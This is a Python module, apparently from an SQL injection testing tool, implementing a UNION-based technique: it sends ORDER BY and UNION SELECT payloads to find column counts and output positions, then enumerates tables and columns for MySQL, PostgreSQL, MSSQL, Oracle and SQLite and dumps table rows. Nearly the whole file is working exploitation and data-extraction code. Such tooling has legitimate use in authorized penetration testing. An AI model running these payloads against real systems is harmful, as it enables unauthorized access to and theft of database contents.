"""UNION-based SQL injection technique."""

from typing import Dict, List, Optional, Generator, Tuple
import re
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class UnionBased(BaseTechnique):
    """UNION-based SQL injection detection and exploitation."""

    name = "UNION-based"
    risk_level = 1

    # Markers for detecting output position
    MARKERS = [
        "sqli_marker_{}",
        "0x7371706c695f6d61726b65725f{}",  # hex encoded
    ]

    def get_payloads(self) -> Generator[str, None, None]:
        """Generate UNION-based payloads."""
        # ORDER BY for column count detection
        for i in range(1, 51):
            yield f"' ORDER BY {i}-- -"
            yield f'" ORDER BY {i}-- -'
            yield f") ORDER BY {i}-- -"

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test for UNION-based injection."""
        # Step 1: Detect column count
        column_count = self._detect_columns(point)
        if column_count is None:
            return None

        # Step 2: Find injectable columns
        injectable_positions = self._find_injectable_columns(point, column_count)

        if injectable_positions:
            payload = self._build_union_payload(column_count)
            return TechniqueResult(
                vulnerable=True,
                payload=payload,
                confidence=0.9,
                dbms=None,
                details={
                    'column_count': column_count,
                    'injectable_positions': injectable_positions,
                }
            )

        return None

    def _detect_columns(self, point: InjectionPoint) -> Optional[int]:
        """Detect number of columns using ORDER BY."""
        # Binary search approach
        low, high = 1, 50

        # First find upper bound
        for i in range(1, 51):
            payload = f"' ORDER BY {i}-- -"
            resp, _ = self.make_request(point, payload)

            if resp:
                has_error, _ = self.response_analyzer.detect_sql_error(resp.text)
                if has_error or self._is_order_by_error(resp.text, i):
                    return i - 1 if i > 1 else None

        # Try NULL method if ORDER BY didn't work
        return self._detect_columns_null(point)

    def _detect_columns_null(self, point: InjectionPoint) -> Optional[int]:
        """Detect columns using UNION SELECT NULL method."""
        for i in range(1, 51):
            nulls = ','.join(['NULL'] * i)
            payload = f"' UNION SELECT {nulls}-- -"
            resp, _ = self.make_request(point, payload)

            if resp:
                has_error, _ = self.response_analyzer.detect_sql_error(resp.text)
                if not has_error and not self._is_column_mismatch_error(resp.text):
                    return i

        return None

    def _is_order_by_error(self, content: str, column: int) -> bool:
        """Check if response indicates ORDER BY column doesn't exist."""
        patterns = [
            rf"Unknown column '{column}'",
            rf"ORDER BY position {column}",
            r"ORDER BY clause",
            r"Invalid column",
            r"Unknown column",
        ]
        return any(re.search(p, content, re.IGNORECASE) for p in patterns)

    def _is_column_mismatch_error(self, content: str) -> bool:
        """Check if response indicates column count mismatch."""
        patterns = [
            r"different number of columns",
            r"UNION.+SELECT.+have.+different.+number",
            r"column.+mismatch",
            r"number of columns.+must be equal",
        ]
        return any(re.search(p, content, re.IGNORECASE) for p in patterns)

    def _find_injectable_columns(self, point: InjectionPoint,
                                  column_count: int) -> List[int]:
        """Find which columns can display output."""
        injectable = []

        # Build UNION with markers
        columns = []
        for i in range(column_count):
            marker = self.MARKERS[0].format(i)
            columns.append(f"'{marker}'")

        payload = f"' UNION SELECT {','.join(columns)}-- -"
        resp, _ = self.make_request(point, payload)

        if resp:
            for i in range(column_count):
                marker = self.MARKERS[0].format(i)
                if marker in resp.text:
                    injectable.append(i)

        return injectable

    def _build_union_payload(self, column_count: int) -> str:
        """Build basic UNION payload."""
        nulls = ','.join(['NULL'] * column_count)
        return f"' UNION SELECT {nulls}-- -"

    def extract_data(self, point: InjectionPoint, query: str,
                     column_count: int = None, position: int = None,
                     dbms: str = None) -> Optional[str]:
        """Extract data using UNION-based technique."""
        if column_count is None:
            column_count = self._detect_columns(point)
            if column_count is None:
                return None

        if position is None:
            positions = self._find_injectable_columns(point, column_count)
            position = positions[0] if positions else 0

        # Build extraction payload
        columns = ['NULL'] * column_count
        columns[position] = f"({query})"

        payload = f"' UNION SELECT {','.join(columns)}-- -"
        resp, _ = self.make_request(point, payload)

        if resp:
            return self._extract_result(resp.text, query)

        return None

    def _extract_result(self, content: str, query: str) -> Optional[str]:
        """Extract query result from response."""
        # This is heuristic - look for data that wasn't in baseline
        if self.baseline_response:
            baseline_text = self.baseline_response.text

            # Find new content
            for line in content.split('\n'):
                line = line.strip()
                if line and line not in baseline_text and len(line) < 500:
                    # Filter out HTML tags
                    clean = re.sub(r'<[^>]+>', '', line).strip()
                    if clean and not clean.startswith('<'):
                        return clean

        return None

    def get_tables(self, point: InjectionPoint, column_count: int = None,
                   position: int = None, dbms: str = None) -> List[str]:
        """Get list of tables."""
        dbms = dbms or self.target_dbms or 'mysql'

        table_queries = {
            'mysql': "SELECT table_name FROM information_schema.tables WHERE table_schema=database()",
            'postgresql': "SELECT table_name FROM information_schema.tables WHERE table_schema='public'",
            'mssql': "SELECT name FROM sys.tables",
            'oracle': "SELECT table_name FROM all_tables WHERE owner=USER",
            'sqlite': "SELECT name FROM sqlite_master WHERE type='table'",
        }

        query = table_queries.get(dbms, table_queries['mysql'])

        # Extract tables one by one using LIMIT/OFFSET
        tables = []
        for offset in range(0, 100):
            if dbms in ['mysql', 'postgresql', 'sqlite']:
                limited_query = f"{query} LIMIT 1 OFFSET {offset}"
            elif dbms == 'mssql':
                limited_query = f"SELECT TOP 1 name FROM (SELECT name, ROW_NUMBER() OVER (ORDER BY name) as rn FROM sys.tables) t WHERE rn={offset+1}"
            elif dbms == 'oracle':
                limited_query = f"SELECT table_name FROM (SELECT table_name, ROWNUM rn FROM all_tables WHERE owner=USER) WHERE rn={offset+1}"
            else:
                limited_query = f"{query} LIMIT 1 OFFSET {offset}"

            result = self.extract_data(point, limited_query, column_count, position, dbms)
            if result:
                tables.append(result)
            else:
                break

        return tables

    def get_columns(self, point: InjectionPoint, table: str,
                    column_count: int = None, position: int = None,
                    dbms: str = None) -> List[str]:
        """Get columns for a table."""
        dbms = dbms or self.target_dbms or 'mysql'

        column_queries = {
            'mysql': f"SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
            'postgresql': f"SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
            'mssql': f"SELECT column_name FROM information_schema.columns WHERE table_name='{table}'",
            'oracle': f"SELECT column_name FROM all_tab_columns WHERE table_name='{table}'",
            'sqlite': f"SELECT name FROM pragma_table_info('{table}')",
        }

        query = column_queries.get(dbms, column_queries['mysql'])

        columns = []
        for offset in range(0, 100):
            if dbms in ['mysql', 'postgresql', 'sqlite']:
                limited_query = f"{query} LIMIT 1 OFFSET {offset}"
            else:
                limited_query = f"{query}"  # Would need DBMS-specific limiting

            result = self.extract_data(point, limited_query, column_count, position, dbms)
            if result:
                columns.append(result)
            else:
                break

        return columns

    def dump_table(self, point: InjectionPoint, table: str, columns: List[str],
                   column_count: int = None, position: int = None,
                   dbms: str = None, limit: int = 10) -> List[Dict]:
        """Dump table data."""
        dbms = dbms or self.target_dbms or 'mysql'
        rows = []

        col_list = ','.join(columns)
        concat_query = self._build_concat_query(columns, dbms)

        for offset in range(0, limit):
            query = f"SELECT {concat_query} FROM {table} LIMIT 1 OFFSET {offset}"
            result = self.extract_data(point, query, column_count, position, dbms)

            if result:
                # Parse concatenated result
                values = result.split(':')
                if len(values) == len(columns):
                    rows.append(dict(zip(columns, values)))
            else:
                break

        return rows

    def _build_concat_query(self, columns: List[str], dbms: str) -> str:
        """Build concatenation query for multiple columns."""
        separator = "':'"

        if dbms in ['mysql']:
            return f"CONCAT_WS(':',{','.join(columns)})"
        elif dbms in ['postgresql', 'oracle', 'sqlite']:
            return "||':'||".join(columns)
        elif dbms == 'mssql':
            return "+':'+".join(columns)
        else:
            return f"CONCAT_WS(':',{','.join(columns)})"
